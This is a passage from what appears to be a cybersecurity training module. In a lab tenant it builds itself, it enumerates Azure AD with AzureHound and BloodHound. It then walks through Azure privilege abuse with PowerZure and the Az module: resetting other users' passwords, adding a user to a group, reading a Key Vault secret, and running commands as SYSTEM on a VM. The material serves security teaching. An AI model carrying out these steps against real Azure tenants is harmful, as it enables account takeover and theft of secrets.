PS C:\Tools\TheEdgeMaker> .\TheEdgeMaker.ps1
```

#### Login with the Azure Account we created
![Microsoft Azure sign-in window for plaintexthackthebox@gmail.com. Options to create an account or recover access. Buttons for Back and Next. Background shows Windows PowerShell.](images/module-69-091.jpg)

#### Execute TheEdgeMaker
```powershell
PS C:\Tools\TheEdgeMaker> .\TheEdgeMaker.ps1

Account                       SubscriptionName     TenantId                             Environment
-------                       ----------------     --------                             -----------
plaintexthackthebox@gmail.com Azure subscription 1 92e13faa-6af8-4501-80b9-421271bc3e38 AzureCloud

Name               : Azure subscription 1 (4c30dd8a-ea98-4d0b-bb15-86f011cafc17) -
                     92e13faa-6af8-4501-80b9-421271bc3e38 - plaintexthackthebox@gmail.com
Account            : plaintexthackthebox@gmail.com
Environment        : AzureCloud
Subscription       : 4c30dd8a-ea98-4d0b-bb15-86f011cafc17
Tenant             : 92e13faa-6af8-4501-80b9-421271bc3e38
TokenCache         :
VersionProfile     :
ExtendedProperties : {}


## Tenant Information
Tenant: plaintexthacktheboxgmail.onmicrosoft.com

The current location is 'East US'. Do you want to change it? (Y/N): N
...SNIP...
```

The output includes the tenant name, in this case: `plaintexthacktheboxgmail.onmicrosoft.com`. We will need this information when to run AzureHound. Make sure to take note of your tenant name.

The Script stops to inform us which is the location of the resources we will create in Azure. By default, it uses `East US`. We will keep this location by pressing `N`.


```powershell
PS C:\Tools\TheEdgeMaker> .\TheEdgeMaker.ps1
...SNIP...

## The current location is 'East US'.

## Creating Users
[+] AAD Account Created Successfully - Emily Smith
[+] AAD Account Created Successfully - Madison Johnson
[+] AAD Account Created Successfully - Avery Williams
[+] AAD Account Created Successfully - Sophia Jones
[+] AAD Account Created Successfully - Olivia Brown
[+] AAD Account Created Successfully - Abigail Davis
[+] AAD Account Created Successfully - Isabella Miller
[+] AAD Account Created Successfully - Mia Wilson
[+] AAD Account Created Successfully - Charlotte Moore
[+] AAD Account Created Successfully - Ava Taylor

## Creating Resource Group

ResourceGroupName : RG-KeyVault
Location          : eastus
ProvisioningState : Succeeded
Tags              :
TagsTable         :
ResourceId        : /subscriptions/4c30dd8a-ea98-4d0b-bb15-86f011cafc17/resourceGroups/RG-KeyVault
ManagedBy         :

[+] Resource group 'RG-KeyVault' created successfully in East US.

...SNIP...
```

Once it is finished, we are ready to execute AzureHound. 

## Using AzureHound

AzureHound is a Go binary that collects data from AzureAD and AzureRM via the MS Graph and Azure REST APIs. It does not use external dependencies and will run on any operating system. We can build [AzureHound](https://github.com/BloodHoundAD/AzureHound) from the source or download it from their [github repository](https://github.com/BloodHoundAD/AzureHound/releases). AzureHound is in the `C:\Tools` directory in the target machine.

There are several authentication methods for AzureHound:
- Username and Password
- JSON Web Token (JWT)
- Refresh Token
- Service Principal Secret
- Service Principal Certificate

For this exercise, we will use a username and password. To learn more about other methods, please visit [AzureHound official documentation](https://bloodhound.specterops.io/collect-data/ce-collection/azurehound#collecting-data-with-azurehound).

We will assume we compromise Isabella Miller's account, and her password is `HacktheboxAcademy01!`. Make sure to replace the domain name `plaintexthacktheboxgmail.onmicrosoft.com` with the corresponding tenant for your environment. 

#### Running AzureHound
```powershell
PS C:\Tools> .\azurehound.exe -u "Isabella.Miller@plaintexthacktheboxgmail.onmicrosoft.com" -p "HacktheboxAcademy01!" list --tenant "plaintexthacktheboxgmail.onmicrosoft.com" -o all.json
AzureHound v1.2.3
Created by the BloodHound Enterprise team - https://bloodhoundenterprise.io

No configuration file located at C:\Users\julio\.config\azurehound\config.json
No configuration file located at C:\Users\julio\.config\azurehound\config.json
2023-02-17T11:09:21-06:00 INF collecting azure objects...
2023-02-17T11:09:21-06:00 INF finished listing all groups count=9
2023-02-17T11:09:22-06:00 INF finished listing all subscriptions count=0
2023-02-17T11:09:22-06:00 INF finished listing all key vaults
2023-02-17T11:09:22-06:00 INF finished listing all resource groups
2023-02-17T11:09:22-06:00 INF finished listing all subscription role assignments
2023-02-17T11:09:22-06:00 INF finished listing all subscription user access admins
2023-02-17T11:09:22-06:00 INF finished listing all resource group role assignments
2023-02-17T11:09:22-06:00 INF finished listing all virtual machines
2023-02-17T11:09:22-06:00 INF finished listing all virtual machine role assignments
2023-02-17T11:09:22-06:00 INF finished listing all key vault role assignments
2023-02-17T11:09:22-06:00 INF finished listing all devices count=0
2023-02-17T11:09:22-06:00 INF finished listing all device owners
2023-02-17T11:09:22-06:00 INF finished listing all users count=11
2023-02-17T11:09:22-06:00 INF finished listing all apps count=1
2023-02-17T11:09:22-06:00 INF warning: unable to process azure management groups; either the organization has no management groups or azurehound does not have the reader role on the root management group.
2023-02-17T11:09:22-06:00 INF finished listing all management group role assignments
2023-02-17T11:09:22-06:00 INF finished listing all management group descendants
2023-02-17T11:09:22-06:00 INF finished listing members for all groups
2023-02-17T11:09:22-06:00 ERR unable to continue processing role assignments for this role error="map[error:map[code:Request_ResourceNotFound innerError:map[client-request-id:a09b506e-758c-4bce-9c49-2f6df2e4776e date:2023-02-17T17:09:11 request-id:a09b506e-758c-4bce-9c49-2f6df2e4776e] message:Resource 'a0b1b346-4d3e-4e8b-98f8-753987be4970' does not exist or one of its queried reference-property objects are not present.]]" roleDefinitionId=a0b1b346-4d3e-4e8b-98f8-753987be4970
2023-02-17T11:09:22-06:00 INF finished listing all group owners
2023-02-17T11:09:22-06:00 INF finished listing all app owners
2023-02-17T11:09:23-06:00 INF finished listing all tenants count=2
2023-02-17T11:09:23-06:00 INF finished listing all service principals count=54
2023-02-17T11:09:23-06:00 INF finished listing all roles count=97
2023-02-17T11:09:23-06:00 INF finished listing all app role assignments
2023-02-17T11:09:23-06:00 INF finished listing all role assignments
2023-02-17T11:09:23-06:00 INF finished listing all service principal owners
2023-02-17T11:09:23-06:00 INF collection completed duration=2.192815s

shutting down gracefully, press ctrl+c again to force
```

Now we need to import the output file `all.json` into BloodHound:

![GIF showcasing the importing the all.json file in BloodHound via drap and drop method.](images/module-69-093.gif)

We can start using BloodHound to identify different attack paths since there are no pre-built queries for Azure. We will use the `Transitive Object Control` option to determine what privileges we have from Isabella's account.

![GIF showcasing the Transitive Object control of the objects the user Isabella.Miller has.](images/module-69-092.gif)

We can identify that Isabel has the `Password Administrator` role, which allows us to reset the passwords of non-administrator users. 

One thing to consider when working with Azure is that, by default, users do not have the privilege to read all Azure objects. There may be objects in Azure that, if the user we authenticate with does not have rights to read, we will not be able to enumerate. For example, if we search and type `AZSubscription:` or `AZVM:`, BloodHound will not return any data because Isabella doesn't have the right to read the subscription object. 

## Next Steps

In the next section, we will explore how to abuse those edges and compromise an account with read privileges over the subscription to enumerate the Azure environment further. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> To avoid any cost after you finish your Azure testing, we recommend you cancel your Azure subscription following these steps: <a href="https://learn.microsoft.com/en-us/azure/cost-management-billing/manage/cancel-azure-subscription">Cancel your Azure subscription</a>. </p>
    </div>
</div>


## Azure Attacks

We have learned how to enumerate Azure resources using AzureHound, and now we need to understand how to abuse those privileges and misconfigurations to attack the Microsoft Azure cloud.

The creators of `PowerZure` developed a framework to perform enumeration and attacks in Azure environments.

[PowerZure](https://github.com/hausec/PowerZure) is a PowerShell project created to assess and exploit resources within Microsoft’s cloud platform, Azure. This project is very similar to PowerView for Active Directory. In this section, we will explore some uses of PowerZure.

While PowerZure simplifies some offensive operations in Azure, some features may not be available in PowerZure. Due to updates in the Azure cloud, they may only work once they are updated. In such cases, we can use `AzureAD` and `Az` Microsoft PowerShell modules to accomplish our goals.

For more information on using these tools, refer to the official documentation for the [AzureAD](https://learn.microsoft.com/en-us/powershell/module/azuread/?view=azureadps-2.0) and [Az](https://learn.microsoft.com/en-us/powershell/azure/new-azureps-module-az?view=azps-9.4.0) modules, and the [PowerZure project](https://powerzure.readthedocs.io/en/latest/). 

## PowerZure

To use PowerZure, we need to sign in to Azure. Open a new PowerShell window as administrator and sign in using Isabella's account:

#### Connecting to Azure 
```powershell
PS C:\Tools\PowerZure> $username = "Isabella.Miller@plaintexthacktheboxgmail.onmicrosoft.com"
PS C:\Tools\PowerZure> $password = ConvertTo-SecureString "HacktheboxAcademy01!" -AsPlainText -Force
PS C:\Tools\PowerZure> $IsabellaCreds = New-Object System.Management.Automation.PSCredential $username, $password
PS C:\Tools\PowerZure> Connect-AzAccount -Credential $IsabellaCreds

Account                                                  SubscriptionName TenantId                             Environm
                                                                                                               ent
-------                                                  ---------------- --------                             --------
Isabella.Miller@plaintexthacktheboxgmail.onmicrosoft.com                  92e13faa-6af8-4501-80b9-421271bc3e38 Azure..
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> In case we had issues using the option <code>-Credential</code> we can still use <code>Connect-AzAccount</code> without options to bring up the Azure authentication window. </p>
    </div>
</div>

Then we need to import the PowerZure module:

#### Importing PowerZure
```powershell
PS C:\Tools\PowerZure> Import-Module .\PowerZure.psd1
8888888b.                                                 ,/    8888888888P
888   Y88b                                              ,'/           d88P
888    888                                            ,' /           d88P
888   d88P  .d88b.  888  888  888  .d88b. 888d888  ,'  /____       d88P    888  888 888d888  .d88b.
8888888P"  d88""88b 888  888  888 d8P  Y8b 888P"  .'____    ,'     d88P     888  888 888P"   d8P  Y8b
888        888  888 888  888  888 88888888 888         /  ,'      d88P      888  888 888     88888888
888        Y88..88P Y88b 888 d88P Y8b.     888        / ,'       d88P       Y88b 888 888     Y8b.
888         "Y88P"   "Y8888888P"   "Y8888  888       /,'        d8888888888  "Y88888 888      "Y8888  version 2.2
                                                    /'

Confused on what to do next? Check out the documentation: https://powerzure.readthedocs.io/ or type Invoke-Powerzure -h for a function table.

Please set your default subscription with Set-AzureSubscription if you have multiple subscriptions. Functions WILL fail if you do not do this. Use Get-AzureCurrentUser to get list your accounts roles & permissions
```

We can use `Invoke-Powerzure -h` to see all available options:

```powershell
PS C:\Tools\PowerZure> Invoke-PowerZure -h

                          PowerZure Version 2.2

                                List of Functions

------------------Info Gathering -------------

Get-AzureADAppOwner ---------------- Returns all owners of all Applications in AAD
Get-AzureADDeviceOwner ------------- Lists the owners of devices in AAD. This will only show devices that have an owner.
Get-AzureADGroupMember ------------- Gathers a specific group or all groups in AzureAD and lists their members.
Get-AzureADRoleMember -------------- Lists the members of a given role in AAD
Get-AzureADUser -------------------- Gathers info on a specific user or all users including their groups and roles in Azure & AzureAD
Get-AzureCurrentUser --------------- Returns the current logged in user name and any owned objects
Get-AzureIntuneScript -------------- Lists available Intune scripts in Azure Intune
Get-AzureLogicAppConnector --------- Lists the connector APIs in Azure
Get-AzureManagedIdentity ----------- Gets a list of all Managed Identities and their roles.
Get-AzurePIMAssignment ------------- Gathers the Privileged Identity Management assignments. Currently, only AzureRM roles are returned.
Get-AzureRole ---------------------- Gets the members of an Azure RBAC role.
Get-AzureRunAsAccount -------------- Finds any RunAs accounts being used by an Automation Account
Get-AzureRolePermission ------------ Finds all roles with a certain permission
Get-AzureSQLDB --------------------- Lists the available SQL Databases on a server
Get-AzureTarget -------------------- Compares your role to your scope to determine what you have access to
Get-AzureTenantId ------------------ Returns the ID of a tenant belonging to a domain
Show-AzureKeyVaultContent ---------- Lists all available content in a key vault
Show-AzureStorageContent ----------- Lists all available storage containers, shares, and tables

------------------Operational --------------

Add-AzureADGroupMember ------------- Adds a user to an Azure AD Group
Add-AzureADRole -------------------- Assigns a specific Azure AD role to a User
Add-AzureADSPSecret ---------------- Adds a secret to a service principal
Add-AzureRole ---------------------- Adds a role to a user in Azure
Connect-AzureJWT ------------------- Logins to Azure using a JWT access token.
Export-AzureKeyVaultContent -------- Exports a Key as PEM or Certificate as PFX from the Key Vault
Get-AzureKeyVaultContent ----------- Get the secrets and certificates from a specific Key Vault or all of them
Get-AzureRunAsCertificate ---------- Will gather a RunAs accounts certificate if one is being used by an automation account, which can then be used to login as that account.
Get-AzureRunbookContent ------------ Gets a specific Runbook and displays its contents or all runbook contents
Get-AzureStorageContent ------------ Gathers a file from a specific blob or File Share
Get-AzureVMDisk -------------------- Generates a link to download a Virtual Machiche’s disk. The link is only available for 24 hours.
Invoke-AzureCommandRunbook --------- Will execute a supplied command or script from a Runbook if the Runbook is configured with a “RunAs” account
Invoke-AzureCustomScriptExtension -- Runs a PowerShell script by uploading it as a Custom Script Extension
Invoke-AzureMIBackdoor ------------- Creates a managed identity for a VM and exposes the REST API on it to make it a persistent JWT backdoor generator.
Invoke-AzureRunCommand ------------- Will run a command or script on a specified VM
Invoke-AzureRunMSBuild ------------- Will run a supplied MSBuild payload on a specified VM.
Invoke-AzureRunProgram ------------- Will run a given binary on a specified VM
Invoke-AzureVMUserDataAgent -------- Deploys the agent used by Invoke-AzureVMUserDataCommand
Invoke-AzureVMUserDataCommand ------ Executes a command using the userData channel on a specified Azure VM.
New-AzureADUser -------------------- Creates a user in Azure Active Directory
New-AzureBackdoor ------------------ Creates a backdoor in Azure via Service Principal
New-AzureIntuneScript -------------- Uploads a PS script to Intune
Set-AzureElevatedPrivileges -------- Elevates the user’s privileges from Global Administrator in AzureAD to include User Access Administrator in Azure RBAC.
Set-AzureSubscription -------------- Sets default subscription. Necessary if in a tenant with multiple subscriptions.
Set-AzureADUserPassword ------------ Sets a user’s password
Start-AzureRunbook ----------------- Starts a Runbook
```

In our initial enumeration, we identified a group named `Subscription Reader` owned by `Charlotte`, an account that Isabella has the right to change the password. Although we have no precise way of guaranteeing that this group has read privileges on the subscription, there is a possibility that the administrator has given read rights to this group on the subscription because of the name it has. 

![BloodHound graph showing relationships: ISABELLA.MILLER@... can AZResetPassword for CHARLOTTE.MOORE@..., who AZOwns SUBSCRIPTION READER@DEFAULT DIRECTORY.](images/module-69-094.jpg)

To compromise this group, we must abuse two edges: `AZResetPassword` and `AZOwns`. Let's start by modifying Charlotte's password and then using her account to add herself to the `Subscription Reader` group.

#### Password Reset Charlotte
```powershell
PS C:\Tools\PowerZure> Set-AzureADUserPassword -Username Charlotte.Moore@plaintexthacktheboxgmail.onmicrosoft.com -Password HacktheboxPwnCloud01
```

Now we need to connect to Azure using Charlotte's credentials:

#### Connect as Charlotte
```powershell
PS C:\Tools\PowerZure> $username = "Charlotte.Moore@plaintexthacktheboxgmail.onmicrosoft.com"
PS C:\Tools\PowerZure> $password = ConvertTo-SecureString "HacktheboxPwnCloud01" -AsPlainText -Force
PS C:\Tools\PowerZure> $CharlotteCreds = New-Object System.Management.Automation.PSCredential $username, $password
PS C:\Tools\PowerZure> Connect-AzAccount -Credential $CharlotteCreds

Account                                                  SubscriptionName TenantId                             Environment
-------                                                  ---------------- --------                             -----------
Charlotte.Moore@plaintexthacktheboxgmail.onmicrosoft.com                  92e13faa-6af8-4501-80b9-421271bc3e38 AzureCloud
```

With Charlotte's access, we can now add any user as a member of "Subscription Reader" for simplicity, we will add herself:

#### Adding Charlotte as a member of a group
```powershell
PS C:\Tools\PowerZure> Add-AzureADGroupMember -Group "Subscription Reader" -Username Charlotte.Moore@plaintexthacktheboxgmail.onmicrosoft.com
PS C:\Tools\PowerZure> Get-AzureADGroupMember -Group "Subscription Reader"


@odata.type                     : #microsoft.graph.user
id                              : 0bdf0dca-c1bc-4172-857b-c7b4e539c47b
deletedDateTime                 :
accountEnabled                  : True
ageGroup                        :
businessPhones                  : {}
city                            :
createdDateTime                 : 2023-02-17T15:44:10Z
creationType                    :
companyName                     :
consentProvidedForMinor         :
country                         :
department                      :
displayName                     : Charlotte Moore
...SNIP...
```

Now, we can enumerate the Azure tenant again with Charllote's credentials. If the group has read access for the subscription, we should discover new objects and attack paths:

#### Running AzureHound as Charlotte
```powershell
PS C:\Tools> .\azurehound.exe -u "Charlotte.Moore@plaintexthacktheboxgmail.onmicrosoft.com" -p "HacktheboxPwnCloud01" list --tenant "plaintexthacktheboxgmail.onmicrosoft.com" -o all-charlote.json
AzureHound v1.2.3
Created by the BloodHound Enterprise team - https://bloodhoundenterprise.io

No configuration file located at C:\Users\julio\.config\azurehound\config.json
No configuration file located at C:\Users\julio\.config\azurehound\config.json
2023-02-17T13:49:52-06:00 INF collecting azure objects...
2023-02-17T13:49:53-06:00 INF finished listing all groups count=9
2023-02-17T13:49:53-06:00 INF finished listing all devices count=0
2023-02-17T13:49:53-06:00 INF finished listing all device owners
2023-02-17T13:49:53-06:00 INF finished listing all users count=11
2023-02-17T13:49:53-06:00 INF finished listing all apps count=1
2023-02-17T13:49:53-06:00 INF warning: unable to process azure management groups; either the organization has no management groups or azurehound does not have the reader role on the root management group.
2023-02-17T13:49:53-06:00 INF finished listing all management group role assignments
2023-02-17T13:49:53-06:00 INF finished listing all management group descendants
2023-02-17T13:49:53-06:00 INF finished listing all tenants count=2
2023-02-17T13:49:54-06:00 INF finished listing members for all groups
2023-02-17T13:49:54-06:00 INF finished listing all group owners
2023-02-17T13:49:54-06:00 INF finished listing all app owners
2023-02-17T13:49:54-06:00 INF finished listing all subscriptions count=1
2023-02-17T13:49:54-06:00 INF finished listing all resource groups
2023-02-17T13:49:54-06:00 INF finished listing all subscription role assignments
2023-02-17T13:49:54-06:00 INF finished listing all subscription user access admins
2023-02-17T13:49:54-06:00 ERR unable to continue processing role assignments for this role error="map[error:map[code:Request_ResourceNotFound innerError:map[client-request-id:e7dac294-f86e-4685-8a90-533ff35a8f37 date:2023-02-17T19:49:43 request-id:e7dac294-f86e-4685-8a90-533ff35a8f37] message:Resource 'a0b1b346-4d3e-4e8b-98f8-753987be4970' does not exist or one of its queried reference-property objects are not present.]]" roleDefinitionId=a0b1b346-4d3e-4e8b-98f8-753987be4970
2023-02-17T13:49:54-06:00 INF finished listing all resource group role assignments
2023-02-17T13:49:54-06:00 INF finished listing all service principals count=54
2023-02-17T13:49:54-06:00 INF finished listing all virtual machines
2023-02-17T13:49:55-06:00 INF finished listing all roles count=97
2023-02-17T13:49:55-06:00 INF finished listing all app role assignments
2023-02-17T13:49:55-06:00 INF finished listing all key vaults
2023-02-17T13:49:55-06:00 INF finished listing all service principal owners
2023-02-17T13:49:55-06:00 INF finished listing all key vault role assignments
2023-02-17T13:49:55-06:00 INF finished listing all virtual machine role assignments
2023-02-17T13:49:55-06:00 INF finished listing all role assignments
2023-02-17T13:49:55-06:00 INF collection completed duration=2.6605923s

shutting down gracefully, press ctrl+c again to force
```

Let's import the output `all-charlote.json` to BloodHound and search for the `Transitive Object Control` option for Isabella one more time.

![BloodHound graph showing ISABELLA.MILLER@... with AZResetPassword permissions for multiple users, including AVA.TAYLOR@... and MADISON.JOHNSON@.... Connections to resources like PRODUCTION, AZVM-01, and groups like HR GROUP@DEFAULT DIRECTORY.](images/module-69-096.jpg)

We had 3 new object a [Key Vault](https://learn.microsoft.com/en-us/azure/key-vault/general/basic-concepts), a [Resource Group](https://learn.microsoft.com/en-us/azure/azure-resource-manager/management/manage-resource-groups-portal#what-is-a-resource-group) and a [Virtual Machine](https://learn.microsoft.com/en-us/azure/virtual-machines/overview). Let's explore how we can read the contents of the Azure Key Vault and how to execute commands in Azure VM. We will leave the resource group exercise so you can investigate how to abuse it.

## Reading an Azure Key Vault

Azure Key Vault is a cloud service for securely storing and accessing secrets. A secret is anything that you want to tightly control access to, such as API keys, passwords, certificates, or cryptographic keys.

We can use BloodHound to identify the attack path from `Isabella` to the Key Vault `HTB-SECRETPLAINTEXT96519`:

![BloodHound graph showing ISABELLA.MILLER@... with AZResetPassword permission for AVA.TAYLOR@..., who is an AZContributor to HTB-SECRETPLAINTEXT96519.](images/module-69-095.jpg)

To execute this attack, we will have to reset Ava Taylor's credentials, log in as Ava Taylor and then use the Powershell Az module to read the contents of the Key Vault.

To reset Ava Taylor's password, we will have to log in as Isabella:

#### Connect as Isabella
```powershell
PS C:\Tools\PowerZure> $username = "Isabella.Miller@plaintexthacktheboxgmail.onmicrosoft.com"
PS C:\Tools\PowerZure> $password = ConvertTo-SecureString "HacktheboxAcademy01!" -AsPlainText -Force
PS C:\Tools\PowerZure> $IsabellaCreds = New-Object System.Management.Automation.PSCredential $username, $password
PS C:\Tools\PowerZure> Connect-AzAccount -Credential $IsabellaCreds

Account                                                  SubscriptionName TenantId                             Environment
-------                                                  ---------------- --------                             -----------
Isabella.Miller@plaintexthacktheboxgmail.onmicrosoft.com                  92e13faa-6af8-4501-80b9-421271bc3e38 AzureCloud
```

#### Reset Ava Taylor's Credentials
```powershell
PS C:\Tools\PowerZure> Set-AzureADUserPassword -Username Ava.Taylor@plaintexthacktheboxgmail.onmicrosoft.com -Password HacktheboxPwnCloud01
```

#### Connect as Ava Taylor
```powershell
PS C:\Tools\PowerZure> $username = "Ava.Taylor@plaintexthacktheboxgmail.onmicrosoft.com"
PS C:\Tools\PowerZure> $password = ConvertTo-SecureString "HacktheboxPwnCloud01" -AsPlainText -Force
PS C:\Tools\PowerZure> $AvaCreds = New-Object System.Management.Automation.PSCredential $username, $password
PS C:\Tools\PowerZure> Connect-AzAccount -Credential $AvaCreds

Account                                             SubscriptionName     TenantId                             Environment
-------                                             ----------------     --------                             -----------
Ava.Taylor@plaintexthacktheboxgmail.onmicrosoft.com Azure subscription 1 92e13faa-6af8-4501-80b9-421271bc3e38 AzureCloud
```

To retrieve the password, we will use the Az PowerShell module instead of PowerZure. A Key Vault can have multiple secrets, keys, and certificates. We need to get the name of the secret within the Key Vault: 

#### Search Azure Key Vault Secret name
```powershell
PS C:\Tools> Get-AzKeyVaultSecret -VaultName HTB-SECRETPLAINTEXT96519
Vault Name   : htb-secretplaintext96519
Name         : HTBKeyVault
Version      :
Id           : https://htb-secretplaintext96519.vault.azure.net:443/secrets/HTBKeyVault
Enabled      : True
Expires      :
Not Before   :
Created      : 2/17/2023 4:44:48 PM
Updated      : 2/17/2023 4:44:48 PM
Content Type :
Tags         :
```

The name is `HTBKeyVault`. Now we need to get the secret. The secret is stored as a secure string, and we need to convert its value back to plain text.

#### Getting the Secret in the Azure Key Vault
```powershell
PS C:\Tools> $secret = Get-AzKeyVaultSecret -VaultName HTB-SECRETPLAINTEXT96519 -Name HTBKeyVault
PS C:\Tools> [System.Net.NetworkCredential]::new('', $secret.SecretValue).Password
ImHack1nGTooM4ch!
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> There's an option in PowerZure to read the content of the Key Vault, but it was not working properly at the time of writing this module.</p>
    </div>
</div>

## Execute Commands in Azure VM

An Azure virtual machine gives you the flexibility of virtualization without buying and maintaining the physical hardware that runs it. However, you still need to maintain the virtual machine by performing tasks such as configuring, patching, and installing the software that runs on it. 

We can use BloodHound to identify the attack path from `Isabella` to the Key Vault `AZVM-01`:

![BloodHound graph showing ISABELLA.MILLER@... with AZResetPassword permission for MADISON.JOHNSON@..., who AZOwns AZVM-01.](images/module-69-097.jpg)

To execute this attack, we will have to reset Madison Johnson's credentials, log in as Madison Johnson and then use the `PowerZure` module to execute command in the VM. We will also demonstrate how to do the same with the PowerShell `Az` module.

To reset Madison Johnson's password, we will have to log in as Isabella:

#### Connect as Isabella to reset Madison's password
```powershell
PS C:\Tools\PowerZure> $username = "Isabella.Miller@plaintexthacktheboxgmail.onmicrosoft.com"
PS C:\Tools\PowerZure> $password = ConvertTo-SecureString "HacktheboxAcademy01!" -AsPlainText -Force
PS C:\Tools\PowerZure> $IsabellaCreds = New-Object System.Management.Automation.PSCredential $username, $password
PS C:\Tools\PowerZure> Connect-AzAccount -Credential $IsabellaCreds

Account                                                  SubscriptionName TenantId                             Environment
-------                                                  ---------------- --------                             -----------
Isabella.Miller@plaintexthacktheboxgmail.onmicrosoft.com                  92e13faa-6af8-4501-80b9-421271bc3e38 AzureCloud
```

#### Reset Madison Johnson Credentials
```powershell
PS C:\Tools\PowerZure> Set-AzureADUserPassword -Username Madison.Johnson@plaintexthacktheboxgmail.onmicrosoft.com -Password HacktheboxPwnCloud01
```

#### Connect as Madison Johnson
```powershell
PS C:\Tools\PowerZure> $username = "Madison.Johnson@plaintexthacktheboxgmail.onmicrosoft.com"
PS C:\Tools\PowerZure> $password = ConvertTo-SecureString "HacktheboxPwnCloud01" -AsPlainText -Force
PS C:\Tools\PowerZure> $MadisonCreds = New-Object System.Management.Automation.PSCredential $username, $password
PS C:\Tools\PowerZure> Connect-AzAccount -Credential $MadisonCreds

Account                                                  SubscriptionName     TenantId                             Environment
-------                                                  ----------------     --------                             -----------
Madison.Johnson@plaintexthacktheboxgmail.onmicrosoft.com Azure subscription 1 92e13faa-6af8-4501-80b9-421271bc3e38 AzureCloud
```

To use PowerZure to execute commands on a VM, we can use the `Invoke-AzureRunCommand` commandlet with the arguments `VMName` and `Command` to specify the command we want to execute.

#### Execute Commands in Azure VM using PowerZure
```powershell
PS C:\Tools> Invoke-AzureRunCommand -VMName "AZVM-01" -Command whoami
VERBOSE: Performing the operation "Invoke" on target "AZVM-01".
nt authority\system
```

To use the `Az` module, we need to provide a few more arguments: `-ResourceGroupName`, which is `Production`, set `-CommandId` to `RunPowerShellScript` with `-ScriptString` and specify the command we want to run on the machine, in this case, `whoami`:

#### Execute Commands in Azure VM using Az PowerShell Module
```powershell
PS C:\Tools> Invoke-AzVMRunCommand -ResourceGroupName "PRODUCTION" -CommandId "RunPowerShellScript" -VMName "AZVM-01" -ScriptString "whoami"

Value[0]        :
  Code          : ComponentStatus/StdOut/succeeded
  Level         : Info
  DisplayStatus : Provisioning succeeded
  Message       : nt authority\system
Value[1]        :
  Code          : ComponentStatus/StdErr/succeeded
  Level         : Info
  DisplayStatus : Provisioning succeeded
  Message       :
Status          : Succeeded
Capacity        : 0
Count           : 0
```

----

## Next Steps

We have had the opportunity to explore how to use BloodHound to enumerate Active Directory and Azure environments and understand the uses we can put this tool to from the perspective of red and blue teams to attack and defend. 

However, these environments are constantly evolving, so we must keep up to date with the changes and how BloodHound incorporates new capabilities to help us enumerate Microsoft environments. 

In the next section, we will use the knowledge gained to enumerate an Active Directory and Azure environment and answer questions using BloodHound data.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> To avoid any cost after you finish your Azure testing, we recommend you cancel your Azure subscription following these steps: <a href="https://learn.microsoft.com/en-us/azure/cost-management-billing/manage/cancel-azure-subscription">Cancel your Azure subscription</a>. </p>
    </div>
</div>


# Skills Assessment

----

The `INLANEFREIGHT` organization has contracted your firm to perform an Active Directory and Azure security assessment. To provide maximum coverage and provide the client with visual representations of potential misconfigurations, your team has chosen to use the `BloodHound` tool for part of the assessment. 

The customer must answer some questions about the security of particular Active Directory and Azure users, groups, and assets. 

Your team collected the information using SharpHound and AzureHound and placed it in the SA.zip file. Your job is to be able to respond to the customer's concerns regarding the security of the environment your team has already analyzed. 

Download the SA.zip file containing the BloodHound and AzureHound data, unzip it, and analyze it using BloodHound to answer these questions to complete this module.

----

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Questions:</b> If you are using PwnBox, an option to transfer the file is to open this section within PwnBox and download the file. </p>
    </div>
</div>


